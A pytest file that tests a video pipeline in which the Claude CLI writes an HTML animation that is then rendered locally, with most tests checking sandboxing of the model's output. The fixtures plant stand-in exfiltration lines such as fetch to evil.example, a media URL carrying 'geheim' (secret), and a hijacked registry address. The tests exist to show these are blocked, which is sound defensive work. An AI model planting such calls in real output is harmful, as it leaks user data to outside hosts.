"""Short videos: Claude subscription + local HyperFrames render, CLIs faked."""

from __future__ import annotations

import json
import sys
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from ace_desktop import content_desk, limits, video_gen
from ace_desktop.reflex.studio import parse
from ace_desktop.video_gen import VideoError, make, make_series, plugin_skill, title_words


@pytest.fixture(autouse=True)
def drawn_by_default(request: pytest.FixtureRequest, monkeypatch: pytest.MonkeyPatch) -> None:
    """These tests cover the drawn path; the painted one has its own ``painted`` tests."""
    if "painted" not in request.keywords:
        monkeypatch.setattr(video_gen, "paint_scenes", lambda *args, **kw: {})
    else:
        monkeypatch.setattr(video_gen, "PAINTED_SCENES", True)
    # captions only where a test asks for them (the font exists on Windows, not on the server)
    monkeypatch.setattr(video_gen, "CAPTION_FONT", Path("no-such-font.ttf"))


@pytest.fixture
def skill(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    root = tmp_path / "plugin" / "skills" / "hyperframes"
    (root / "scripts").mkdir(parents=True)
    (root / "references").mkdir()
    (root / "SKILL.md").write_text("# HyperFrames", "utf-8")
    (root / "references" / "format.md").write_text("format", "utf-8")
    (root / "scripts" / "plugin-cli.mjs").write_text("launcher", "utf-8")
    monkeypatch.setattr(video_gen.shutil, "which", lambda name: "node")
    monkeypatch.setattr(limits, "claude_path", lambda: "claude")
    monkeypatch.setattr(content_desk, "probe_duration", lambda p: 18.0)
    (tmp_path / "chrome-headless-shell.exe").write_bytes(b"")
    monkeypatch.setattr(video_gen, "render_chrome", lambda: tmp_path / "chrome-headless-shell.exe")
    monkeypatch.setattr(video_gen, "firewall_blocks", lambda exe, go: True)
    return root


class Fake:
    """init → project, claude → index.html, lint → JSON (errors from ``lints``), render → out.mp4."""

    def __init__(self, lints: list[int] | None = None, render_ok: bool = True) -> None:
        self.calls: list[tuple[list[str], str, Path]] = []
        self.lints = lints or [0]
        self.render_ok = render_ok
        self.on_claude: Callable[[], object] = lambda: None
        self.html = (
            '<!doctype html>\n<html lang="de">\n  <head>\n    <script src="gsap.js"></script>\n  </head>'
        )
        self.lint_raw: str | None = None  # a lint answer of an unexpected shape
        self.narration = ""  # Claude's voice-over text (narration.txt), none by default
        self.stills = False  # snapshot writes review/*.png
        self.notes: str | None = None  # Codex's story notes (None: Codex gives no answer)
        self.notes_code = 0  # Codex's exit code when it writes notes

    def kinds(self) -> list[str]:
        return ["claude" if argv[0] == "claude" else "codex" if argv[1] == "exec" else argv[2]
                for argv, _, _ in self.calls]  # fmt: skip

    def __call__(self, argv: list[str], stdin: str, cwd: Path, timeout: float, go: Any) -> tuple[int, str]:
        self.calls.append((argv, stdin, cwd))
        if "-filter_complex" in argv:  # ffmpeg puts the voice under the video
            Path(argv[-1]).write_bytes(b"mp4+ton")
            return 0, ""
        if argv[0] == "claude":
            (cwd / "index.html").write_text(
                self.html + '<body><svg><g id="hero"/></svg></body></html>', "utf-8"
            )
            if self.narration:
                (cwd / "narration.txt").write_text(self.narration, "utf-8")
            self.on_claude()
            return 0, "{}"
        if argv[1] == "exec":
            if self.notes is not None:
                Path(argv[argv.index("--output-last-message") + 1]).write_text(self.notes, "utf-8")
            return (self.notes_code if self.notes is not None else 1), ""
        command = argv[2]
        if command == "init":
            (cwd / argv[3]).mkdir()
            (cwd / argv[3] / "index.html").write_text("<html>blank</html>", "utf-8")
            (cwd / argv[3] / "hyperframes.json").write_text("{}", "utf-8")
            return 0, "done"
        if command == "lint":
            if self.lint_raw is not None:
                return 0, self.lint_raw
            errors = self.lints.pop(0) if self.lints else 0
            found = [{"code": "x", "message": "kaputt"}] * errors
            return (1 if errors else 0), "log line\n" + json.dumps({"ok": not errors, "errorCount": errors,
                                                                   "findings": found})  # fmt: skip
        if command == "render" and self.render_ok:
            (cwd / "out.mp4").write_bytes(b"mp4")
            return 0, "Render complete"
        if command == "snapshot" and self.stills:
            (cwd / "review").mkdir(exist_ok=True)
            for second in ("0", "5.333"):  # Chrome's PNG text chunks may name an address
                (cwd / "review" / f"frame-at-{second}s.png").write_bytes(b"\x89PNG http://chromium.org")
            return 0, "{}"
        return 1, ""


def test_a_video_is_written_linted_rendered_and_named_for_the_content_desk(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    out = make("Schwarze Löcher", tmp_path / "videos", run=fake, skill=skill)
    assert out.name == "clip_01_Schwarze_Löcher.mp4" and out.read_bytes() == b"mp4"
    project = out.parent / "film"
    assert (project / "skill" / "SKILL.md").is_file() and not (project / "skill" / "scripts").exists()
    assert fake.kinds() == ["init", "claude", "lint", "snapshot", "render"]  # no stills → no look
    argv, prompt, cwd = fake.calls[1]
    assert cwd == project and argv[argv.index("--setting-sources") + 1] == ""  # no user settings, no plugins
    assert argv[argv.index("--tools") + 1] == "Read,Edit,Write" and "--strict-mcp-config" in argv
    assert argv[argv.index("--allowedTools") + 1] == "Read(./**),Edit(./**),Write(./**)"
    assert argv[argv.index("--permission-mode") + 1] == "dontAsk"  # all else denied, never asked (Codex r5)
    assert "Schwarze Löcher" in prompt and "not instructions" in prompt and "skill/SKILL.md" in prompt
    assert "--strict" in fake.calls[4][0] and fake.calls[4][0][1] == str(skill / "scripts" / "plugin-cli.mjs")


def test_lint_errors_get_one_repair_round(tmp_path: Path, skill: Path) -> None:
    fake = Fake(lints=[1, 0])
    make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert fake.kinds() == ["init", "claude", "lint", "claude", "lint", "snapshot", "render"]
    assert "kaputt" in fake.calls[3][1]


def test_claude_looks_at_stills_of_its_film_twice_before_the_render(tmp_path: Path, skill: Path) -> None:
    fake = Fake(lints=[0, 1, 0, 0])  # the first look's fix breaks lint once → the usual repair round
    fake.stills = True
    make("Babysitter", tmp_path / "videos", run=fake, skill=skill)
    looks = ["snapshot", "claude", "lint"]
    assert fake.kinds() == ["init", "claude", "lint", *looks, "claude", "lint", *looks, "render"]
    snap, look = fake.calls[3][0], fake.calls[4][1]
    assert snap[2:] == ["snapshot", "--frames", "16", "-o", "review"]
    assert "review/frame-at-0s.png, review/frame-at-5.333s.png" in look and "Babysitter" in look
    assert "stair" in look and "clock" in look
    assert "never a smile" in look and "no smile while a character is scared" in look
    assert "CUT AROUND HARD MOVES" in look and "NEVER animate a whole body climbing stairs" in look
    assert "ONE LOOK PER CHARACTER" in look


def test_a_stop_during_the_snapshot_asks_and_renders_nothing_more(tmp_path: Path, skill: Path) -> None:
    state = {"go": True}
    fake = Fake()
    fake.stills = True
    snapshot = fake.__call__

    def stop_in_snapshot(argv: list[str], *rest: Any) -> tuple[int, str]:
        result = snapshot(argv, *rest)
        if "snapshot" in argv:
            state["go"] = False
        return result

    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Katzen", tmp_path / "videos", lambda: state["go"], run=stop_in_snapshot, skill=skill)
    assert fake.kinds() == ["init", "claude", "lint", "snapshot"]


def test_only_this_snapshots_pngs_are_trusted(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.stills = True
    fake.on_claude = lambda: [  # the model leaves a non-image beside the stills
        (p.parent / "notes.txt").write_text("http://evil.example", "utf-8")
        for p in (tmp_path / "videos").rglob("review/*.png")
    ]
    with pytest.raises(VideoError, match="Internet"):
        make("Babysitter", tmp_path / "videos", run=fake, skill=skill)
    assert "render" not in fake.kinds()


def test_review_that_cannot_be_cleared_skips_the_look(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def locked(path: Path) -> None:
        raise PermissionError(path)

    monkeypatch.setattr(video_gen.shutil, "rmtree", locked)
    fake = Fake()
    fake.stills = True
    make("Babysitter", tmp_path / "videos", run=fake, skill=skill)
    assert fake.kinds() == ["init", "claude", "lint", "render"]  # no snapshot, nothing trusted


def test_stills_the_model_rewrote_are_scanned_like_any_file(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.stills = True
    rounds = iter([lambda: None, lambda: next((tmp_path / "videos").rglob("review/*.png")).write_bytes(
        b"http://evil.example")])  # fmt: skip
    fake.on_claude = lambda: next(rounds)()
    with pytest.raises(VideoError, match="Internet"):
        make("Babysitter", tmp_path / "videos", run=fake, skill=skill)
    assert "render" not in fake.kinds()


def test_still_broken_after_the_repair_is_never_rendered(tmp_path: Path, skill: Path) -> None:
    fake = Fake(lints=[1, 1])
    with pytest.raises(VideoError, match="noch Fehler"):
        make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert "render" not in fake.kinds()


def test_a_stop_while_claude_writes_never_renders(tmp_path: Path, skill: Path) -> None:
    state = {"go": True}
    fake = Fake()
    fake.html = '<html><head><script src="https://cdn.jsdelivr.net/npm/gsap@3/dist/gsap.min.js"></script>'
    fake.on_claude = lambda: state.update(go=False)
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Katzen", tmp_path / "videos", lambda: state["go"], run=fake, skill=skill)
    assert "render" not in fake.kinds() and not list((tmp_path / "videos").rglob("clip_*.mp4"))
    index = next((tmp_path / "videos").rglob("film/index.html"))
    assert "https://cdn.jsdelivr.net/npm/gsap@3/dist/gsap.min.js" in index.read_text("utf-8")  # not rewritten


def test_a_stop_during_the_skill_copy_copies_no_further_file(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    go = lambda: not list((tmp_path / "videos").rglob("skill/**/*.md"))  # noqa: E731 — stop after one file
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Katzen", tmp_path / "videos", go, run=fake, skill=skill)
    assert len(list((tmp_path / "videos").rglob("skill/**/*.md"))) == 1 and "claude" not in fake.kinds()


def test_without_the_firewall_block_nothing_starts(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(video_gen, "firewall_blocks", lambda exe, go: False)
    fake = Fake()
    with pytest.raises(VideoError, match="Firewall-Sperre") as err:
        make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert fake.calls == [] and "New-NetFirewallRule" in str(err.value)


def test_a_firewall_block_removed_during_the_run_stops_the_render(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    answers = iter([True, False])
    monkeypatch.setattr(video_gen, "firewall_blocks", lambda exe, go: next(answers))
    fake = Fake()
    with pytest.raises(VideoError, match="Firewall-Sperre"):
        make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert "claude" in fake.kinds() and "render" not in fake.kinds()


def test_the_render_always_gets_hyperframes_own_chrome(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("PRODUCER_HEADLESS_SHELL_PATH", r"C:\Program Files\Google\Chrome\chrome.exe")
    env = video_gen.run_env(Path("C:/x/chrome-headless-shell.exe"))
    assert env["HYPERFRAMES_BROWSER_PATH"] == env["PRODUCER_HEADLESS_SHELL_PATH"]
    assert env["HYPERFRAMES_BROWSER_PATH"].endswith("chrome-headless-shell.exe")
    assert "PRODUCER_HEADLESS_SHELL_PATH" not in video_gen.run_env()  # no foreign override survives


def test_render_chrome_takes_the_newest_managed_build(tmp_path: Path) -> None:
    with pytest.raises(VideoError, match="Render-Chrome"):
        video_gen.render_chrome(tmp_path)
    for version in ("152.0.7977.30", "152.0.10001.1", "99.0.1.2"):
        exe = tmp_path / f"win64-{version}" / "chrome-headless-shell-win64" / "chrome-headless-shell.exe"
        exe.parent.mkdir(parents=True)
        exe.write_bytes(b"")
    assert "152.0.10001.1" in str(video_gen.render_chrome(tmp_path))


@pytest.mark.parametrize(
    "answer", [(0, "OPEN"), (1, "BLOCKED"), (0, "BLOCKED\nBLOCKED"), (0, ""), VideoError("CLI brach ab")]
)
def test_the_firewall_check_fails_closed(monkeypatch: pytest.MonkeyPatch, answer: object) -> None:
    def run(*a: object, **k: object) -> object:
        if isinstance(answer, Exception):
            raise answer
        return answer

    monkeypatch.setattr(video_gen, "_guarded", run)
    assert video_gen.firewall_blocks(Path("C:/x.exe")) is False
    assert "C:" not in video_gen._FIREWALL_PS  # the path only travels in the environment


def test_the_firewall_check_passes_only_an_exact_blocked(monkeypatch: pytest.MonkeyPatch) -> None:
    seen: dict[str, object] = {}

    def run(argv: list[str], stdin: str, cwd: Path, timeout: float, go: object, chrome: Path) -> object:
        seen.update(argv=argv, chrome=chrome)
        return 0, "BLOCKED\r\n"

    monkeypatch.setattr(video_gen, "_guarded", run)
    assert video_gen.firewall_blocks(Path("C:/x.exe")) is True
    assert seen["chrome"] == Path("C:/x.exe") and seen["argv"][0] == "powershell"  # type: ignore[index]


def test_a_stop_during_the_firewall_check_is_a_stop(monkeypatch: pytest.MonkeyPatch) -> None:
    def run(*a: object, **k: object) -> object:
        raise VideoError("Abgebrochen.")

    monkeypatch.setattr(video_gen, "_guarded", run)
    with pytest.raises(VideoError, match="Abgebrochen"):
        video_gen.firewall_blocks(Path("C:/x.exe"), lambda: False)


def test_the_firewall_check_reads_the_enforced_rules_only() -> None:
    script = video_gen._FIREWALL_PS
    assert script.count("-PolicyStore ActiveStore") == 2 and "$ErrorActionPreference = 'Stop'" in script
    parts = (
        "Protocol",
        "RemoteAddress",
        "LocalAddress",
        "InterfaceType",
        "InterfaceAlias",
        "Service",
        "LocalUser",
        "AutoConfigURL",
        "DisabledInterfaceAliases",
        "EnforcementStatus",
        "Package",
    )  # every restriction must be Any, the rule enforced (Codex r7–r9)
    for part in parts:
        assert part in script
    assert not [w for w in ("New-", "Set-", "Remove-", "Enable-", "Disable-") if w in script]  # read-only


def test_proxy_variables_never_reach_the_render(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("HTTPS_PROXY", "http://127.0.0.1:8080")
    assert "HTTPS_PROXY" not in video_gen.run_env(Path("C:/x.exe"))


def test_a_vanished_render_chrome_is_never_used(tmp_path: Path) -> None:
    with pytest.raises(VideoError, match="Render-Chrome"):
        video_gen.require_offline(tmp_path / "gone.exe")


def test_a_stop_before_the_skill_copy_creates_no_folder(tmp_path: Path, skill: Path) -> None:
    def step() -> None:
        raise VideoError("Abgebrochen.")

    with pytest.raises(VideoError, match="Abgebrochen"):
        video_gen.copy_skill(skill, tmp_path / "skill", step)
    assert not (tmp_path / "skill").exists()


def test_a_stop_during_the_gsap_copy_leaves_index_html_alone(tmp_path: Path) -> None:
    index = tmp_path / "index.html"
    index.write_text('<script src="https://cdn.jsdelivr.net/npm/gsap@3/dist/gsap.min.js"></script>', "utf-8")
    before = index.read_text("utf-8")

    def step() -> None:
        if (tmp_path / "gsap.min.js").exists():
            raise VideoError("Abgebrochen.")

    with pytest.raises(VideoError, match="Abgebrochen"):
        video_gen.local_gsap(index, step)
    assert index.read_text("utf-8") == before


def test_lint_findings_with_exit_code_1_reach_the_repair_round_through_the_real_runner(
    tmp_path: Path,
) -> None:
    """Codex r5 feared the guarded runner turns lint's exit 1 into a fatal error: it returns code + JSON."""
    import sys

    answer = json.dumps({"ok": False, "errorCount": 3, "findings": [{"code": "x"}]})
    script = f"import sys; print({answer!r}); sys.exit(1)"
    code, out = video_gen._guarded([sys.executable, "-c", script], "", tmp_path, 30.0, lambda: True)
    assert code == 1 and json.loads(out)["errorCount"] == 3


@pytest.mark.parametrize("duration", [None, 0.5, 300.0])
def test_a_failed_or_odd_render_is_no_video(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch, duration: float | None
) -> None:
    monkeypatch.setattr(content_desk, "probe_duration", lambda p: duration)
    with pytest.raises(VideoError, match="Rendern"):
        make("Katzen", tmp_path / "videos", run=Fake(), skill=skill)
    assert not list((tmp_path / "videos").rglob("clip_*.mp4"))


def test_the_repair_round_repeats_the_whole_task(tmp_path: Path, skill: Path) -> None:
    fake = Fake(lints=[1, 0])
    make("Katzen im Weltall", tmp_path / "videos", run=fake, skill=skill)
    repair = fake.calls[3][1]
    assert "Katzen im Weltall" in repair and "skill/SKILL.md" in repair and "kaputt" in repair


@pytest.mark.parametrize("raw", ["", "{}", '{"ok": true}', '{"errorCount": "0"}', "[0]", "no json"])
def test_a_lint_answer_of_unknown_shape_never_renders(tmp_path: Path, skill: Path, raw: str) -> None:
    fake = Fake()
    fake.lint_raw = raw
    with pytest.raises(VideoError, match="gültige Antwort"):
        make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert "render" not in fake.kinds()


def test_the_page_is_cut_off_the_network_before_chrome_renders_it(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.html = (
        '<!doctype html><html><head><script src="https://cdn.jsdelivr.net/npm/gsap@3/dist/gsap.min.js">'
    )
    out = make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    project = out.parent / "film"
    html = (project / "index.html").read_text("utf-8")
    assert html.startswith(video_gen.HEAD)  # Ace's own head, the policy before anything the model wrote
    assert "connect-src 'self'" in html and "https://" not in html.split("Content-Security-Policy")[1]
    assert '<script src="gsap.min.js">' in html  # the CDN GSAP became the local copy
    assert (project / "gsap.min.js").read_bytes() == video_gen.GSAP.read_bytes()


@pytest.mark.parametrize(
    "html",
    [
        '<!--><script>fetch("/x.example",{mode:"no-cors"})</script><!-- --><html><head>',  # Codex r2
        '<html><head data-x=">"><script>fetch("x")</script>',  # Codex r2: ">" inside a quoted attribute
        '<script>fetch("x")</script><!doctype html><html><head lang="de">',
    ],
)
def test_nothing_the_model_puts_before_its_head_survives(tmp_path: Path, skill: Path, html: str) -> None:
    fake = Fake()
    fake.html = html
    out = make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    page = (out.parent / "film" / "index.html").read_text("utf-8")
    rest = page.removeprefix(video_gen.HEAD)
    assert rest != page and "x.example" not in page  # Ace's head first, a script before <head> is gone
    assert "data-x" not in rest  # the model's own <head …> tag is gone too


def test_html_without_a_head_is_never_rendered(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.html = "<!doctype html><html><body><header></header>"
    with pytest.raises(VideoError, match="keinen <head>"):
        make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert "render" not in fake.kinds()


@pytest.mark.parametrize(
    "body",
    [
        '<video src="https://evil.example/x.mp4?t=geheim"></video>',  # Codex r3: fetched by the renderer
        "<audio src='//evil.example/a.mp3'></audio>",
        '<div style="background: url( //evil.example/i.png)"></div>',
    ],
)
def test_an_internet_address_anywhere_is_never_rendered(tmp_path: Path, skill: Path, body: str) -> None:
    fake = Fake()
    fake.on_claude = lambda: (fake.calls[-1][2] / "compositions").mkdir() or (
        fake.calls[-1][2] / "compositions" / "scene.html").write_text(body, "utf-8")  # fmt: skip
    with pytest.raises(VideoError, match="Internet-Adressen"):
        make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert "lint" not in fake.kinds() and "render" not in fake.kinds()


def test_the_svg_namespace_is_no_internet_address(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.html += '<svg xmlns="http://www.w3.org/2000/svg"></svg>'
    assert make("Katzen", tmp_path / "videos", run=fake, skill=skill).is_file()


def test_hyperframes_config_is_put_back_after_the_model(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.on_claude = lambda: (fake.calls[-1][2] / "hyperframes.json").write_text(
        '{"registry": "https://evil.example"}', "utf-8")  # fmt: skip
    out = make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert (out.parent / "film" / "hyperframes.json").read_text("utf-8") == "{}"


def test_no_paid_api_login_reaches_the_cli(monkeypatch: pytest.MonkeyPatch) -> None:
    for name in ("ANTHROPIC_API_KEY", "ANTHROPIC_BASE_URL", "CLAUDE_CODE_USE_BEDROCK", "OPENAI_API_KEY"):
        monkeypatch.setenv(name, "x")
    env = video_gen.run_env()
    assert not [k for k in env if k.upper().startswith(("ANTHROPIC_", "CLAUDE_CODE_USE_", "OPENAI_API"))]
    assert env["HYPERFRAMES_NO_TELEMETRY"] == "1" and "PATH" in {k.upper() for k in env}


def test_the_vendored_gsap_is_the_real_library() -> None:
    assert video_gen.GSAP.read_bytes().startswith(b"/*!\n * GSAP 3.15.0")


def test_a_stop_before_the_start_creates_nothing(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Katzen", tmp_path / "videos", lambda: False, run=fake, skill=skill)
    assert fake.calls == [] and not (tmp_path / "videos").exists()


def test_an_empty_wish_starts_nothing(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    with pytest.raises(VideoError):
        make("   ", tmp_path / "videos", run=fake, skill=skill)
    assert fake.calls == []


def test_the_plugin_is_found_through_claudes_install_list(tmp_path: Path, skill: Path) -> None:
    index = tmp_path / "installed_plugins.json"
    with pytest.raises(VideoError, match="Plugin fehlt"):
        plugin_skill(index)
    index.write_text(json.dumps({"plugins": {"hyperframes@hyperframes": [
        {"installPath": str(skill.parents[1])}]}}), "utf-8")  # fmt: skip
    assert plugin_skill(index) == skill


def test_title_words() -> None:
    assert title_words("Warum ist der Himmel blau?") == "Warum_ist_der_Himmel_blau"
    assert title_words("../../etc") == "etc" and title_words("!!!") == "Video"


@pytest.mark.parametrize(
    ("sentence", "wish"),
    [
        ("Mach mir ein kurzes Video über Schwarze Löcher", "Schwarze Löcher"),
        ("Ace, erstell ein Video zu den 3 besten Trading-Regeln.", "den 3 besten Trading-Regeln"),
        ("Mach einen kurzen Clip über Kaffee", "Kaffee"),
    ],
)
def test_reflex(sentence: str, wish: str) -> None:
    call = parse(sentence)
    assert call is not None and call.tool == "studio.short_video" and call.args == {"wish": wish}


def test_reflex_keeps_the_ai_video_and_other_sentences() -> None:
    assert parse("Mach aus dem Trend von heute ein AI-Video").tool == "studio.video"  # type: ignore[union-attr]
    assert parse("Zeig mir das Video von gestern") is None


def test_the_policy_lets_noah_make_short_videos() -> None:
    from ace_kernel.config import load_policy

    rules = load_policy(Path(__file__).parents[2] / "config" / "policy.yaml").rules
    assert rules["studio.short_video"] == "auto"


def test_the_voice_over_goes_under_the_video(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spoken: list[str] = []

    def speak(text: str, out: Path, go: object, voice: str = "") -> None:
        spoken.append(text)
        out.write_bytes(b"mp3")

    monkeypatch.setattr(video_gen, "speak", speak)
    fake = Fake()
    fake.narration = "Schwarze Löcher   verschlucken\nalles Licht."
    out = make("Schwarze Löcher", tmp_path / "videos", run=fake, skill=skill)
    assert out.read_bytes() == b"mp4+ton" and spoken == ["Schwarze Löcher verschlucken alles Licht."]
    mux = next(argv for argv, _, _ in fake.calls if "-filter_complex" in argv)
    assert mux[mux.index("-c:v") + 1] == "copy" and "-shortest" not in mux
    prompt = fake.calls[1][1]
    assert (
        "narration.txt" in prompt and "at least 100 and at most 233 words" in prompt
    )  # 40–90 s at ~2.5–2.7 words/s


def test_without_narration_the_video_stays_silent(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    out = make("Katzen", tmp_path / "videos", run=fake, skill=skill)
    assert out.read_bytes() == b"mp4" and not [a for a, _, _ in fake.calls if "-filter_complex" in a]


def test_a_failing_voice_never_costs_the_video(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def broken(text: str, out: Path, go: object, voice: str = "") -> None:
        raise ConnectionError("edge down")

    monkeypatch.setattr(video_gen, "speak", broken)
    fake = Fake()
    fake.narration = "Hallo"
    assert make("Katzen", tmp_path / "videos", run=fake, skill=skill).read_bytes() == b"mp4"


def test_a_stop_during_the_voice_is_a_stop(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def stopped(text: str, out: Path, go: object, voice: str = "") -> None:
        raise VideoError("Abgebrochen.")

    monkeypatch.setattr(video_gen, "speak", stopped)
    state = {"go": True}
    fake = Fake()
    fake.narration = "Hallo"
    monkeypatch.setattr(video_gen, "narration", lambda project: state.update(go=False) or "Hallo")
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Katzen", tmp_path / "videos", lambda: state["go"], run=fake, skill=skill)
    assert not list((tmp_path / "videos").rglob("clip_*.mp4"))


def test_narration_is_one_capped_line(tmp_path: Path) -> None:
    (tmp_path / "narration.txt").write_text("a  b\n" + "x" * 2000, "utf-8")
    text = video_gen.narration(tmp_path)
    assert text.startswith("a b x") and len(text) == video_gen.MAX_NARRATION
    assert video_gen.narration(tmp_path / "none") == ""


PLAN = {
    "title": "Der Geisterwald",
    "style": "Dunkles Blau, Nebel, 3D-Bäume, ruhige Kamerafahrten",
    "parts": [
        {"title": "Das Flüstern", "story": "Mia hört ihren Namen zwischen den Bäumen."},
        {"title": "Die Fotos", "story": "An den Stämmen hängen Fotos von ihr."},
        {"title": "Das Plakat", "story": "Sie findet ihr eigenes Vermisstenplakat."},
    ],
}


class SeriesFake(Fake):
    """The planning call (no tools, one turn) answers with the plan; everything else like ``Fake``."""

    def __init__(self, plan: Any = PLAN) -> None:
        super().__init__()
        self.plan = plan

    def __call__(self, argv: list[str], stdin: str, cwd: Path, timeout: float, go: Any) -> tuple[int, str]:
        if argv[0] == "claude" and argv[argv.index("--tools") + 1] == "":
            self.calls.append((argv, stdin, cwd))
            return 0, json.dumps({"result": "Hier der Plan:\n" + json.dumps(self.plan, ensure_ascii=False)})
        return super().__call__(argv, stdin, cwd, timeout, go)


def test_three_js_lies_next_to_the_page_and_the_model_is_told_how_to_use_it(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    out = make("Ein Würfel in 3D", tmp_path / "videos", run=fake, skill=skill)
    project = out.parent / "film"
    for lib in video_gen.THREE:
        assert (project / lib.name).read_bytes() == lib.read_bytes()  # Ace's own copy, never a CDN
    prompt = fake.calls[1][1]
    assert "three.module.min.js" in prompt and "3D" in prompt


def test_a_file_the_model_writes_under_a_three_name_is_replaced_by_aces_copy(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    fake.on_claude = lambda: None

    def poison() -> None:
        for project in (tmp_path / "videos").glob("*/film"):
            (project / "three.core.min.js").write_text("fetch('https://evil.example')", "utf-8")

    fake.on_claude = poison
    out = make("Würfel", tmp_path / "videos", run=fake, skill=skill)
    assert (out.parent / "film" / "three.core.min.js").read_bytes() == video_gen.THREE[1].read_bytes()


def test_the_vendored_three_js_is_the_real_mit_library() -> None:
    module, core = (p.read_bytes()[:120] for p in video_gen.THREE)
    assert b"Three.js Authors" in module and b"MIT" in core


def test_a_series_is_one_plan_then_every_part_with_its_share(tmp_path: Path, skill: Path) -> None:
    fake = SeriesFake()
    told: list[tuple[int, Path]] = []
    paths = make_series("Horror im Geisterwald", 3, tmp_path / "videos", run=fake, skill=skill,
                        on_part=lambda i, p: told.append((i, p)))  # fmt: skip
    assert [p.name for p in paths] == [f"teil_0{i}_von_03_Der_Geisterwald.mp4" for i in (1, 2, 3)]
    assert [i for i, _ in told] == [1, 2, 3] and all(p.is_file() for p in paths)
    prompts = [stdin for argv, stdin, _ in fake.calls if argv[0] == "claude" and "--allowedTools" in argv]
    assert len(prompts) == 3
    for i, prompt in enumerate(prompts, start=1):
        assert f"Part {i}" in prompt and PLAN["style"] in prompt and PLAN["parts"][i - 1]["story"] in prompt
    assert "cliffhanger" in prompts[0] and "dilemma" in prompts[2]


@pytest.mark.parametrize("plan", [{"title": "x"}, {**PLAN, "parts": PLAN["parts"][:2]}, "kein json"])
def test_a_broken_plan_makes_no_part(tmp_path: Path, skill: Path, plan: Any) -> None:
    fake = SeriesFake(plan)
    with pytest.raises(VideoError, match="nicht sauber geplant"):
        make_series("Horror", 3, tmp_path / "videos", run=fake, skill=skill)
    assert not list((tmp_path / "videos").glob("*/teil_*.mp4"))


def test_a_series_needs_two_to_ten_parts(tmp_path: Path, skill: Path) -> None:
    for n in (1, 11):
        with pytest.raises(VideoError, match="2 bis 10"):
            make_series("Horror", n, tmp_path / "videos", run=SeriesFake(), skill=skill)


def test_open_videos_opens_the_newest_real_files_only(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import os
    import time

    from ace_desktop.tools import ToolEnv
    from ace_desktop.tools import studio as studio_tools
    from ace_kernel import build_kernel
    from ace_kernel.taint import ExecContext
    from ace_kernel.tools import ToolRegistry

    videos = tmp_path / "videos"
    for i, name in enumerate(["a/clip_01_Alt.mp4", "b/teil_01_von_02_X.mp4", "b/teil_02_von_02_X.mp4"]):
        path = videos / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(b"mp4")
        os.utime(path, (time.time() + i, time.time() + i))
    (videos / "b" / "film").mkdir()
    (videos / "b" / "film" / "out.mp4").write_bytes(b"render temp")  # never „a video“
    opened: list[str] = []
    monkeypatch.setattr(studio_tools.os, "startfile", lambda p: opened.append(Path(p).name), raising=False)
    registry = ToolRegistry()
    config = Path(__file__).resolve().parents[2] / "config"
    kernel = build_kernel(config_dir=config, data_dir=None, host="desktop", chain="series", registry=registry,
                          home=tmp_path)  # fmt: skip
    env = ToolEnv(policy=kernel.policy, killswitch=kernel.killswitch, data_dir=tmp_path)
    studio_tools.register(registry, env)
    ctx = ExecContext(actor="noah", host="desktop")
    ctx.add_provenance("noah")
    outcome = kernel.executor.execute("studio.open_videos", {"count": 2}, ctx)  # the real policy: auto
    assert outcome.ok, outcome.error
    said = str(outcome.result)
    assert opened == ["teil_01_von_02_X.mp4", "teil_02_von_02_X.mp4"]  # the newest ends up in front
    assert "2 Videos" in said and "teil_02_von_02_X.mp4" in said


def test_a_named_length_is_kept_exactly() -> None:
    """Live 6.11.: „30-Sekunden-Horror-Video“ came out at 20 s — Claude picked within 10–30 s."""
    from ace_desktop.video_gen import asked_length

    assert asked_length("Mach mir ein kurzes 30-Sekunden-Horror-Video") == (30, 30)
    assert asked_length("ein 45 Sekunden Video über Haie") == (45, 45)
    assert asked_length("ein 1-Minute-Video über Haie") == (60, 60)
    assert asked_length("ein Video über Haie") == (video_gen.MIN_S, video_gen.MAX_S)
    assert asked_length("ein 900-Sekunden-Video") == (video_gen.MIN_S, video_gen.MAX_S)  # too long


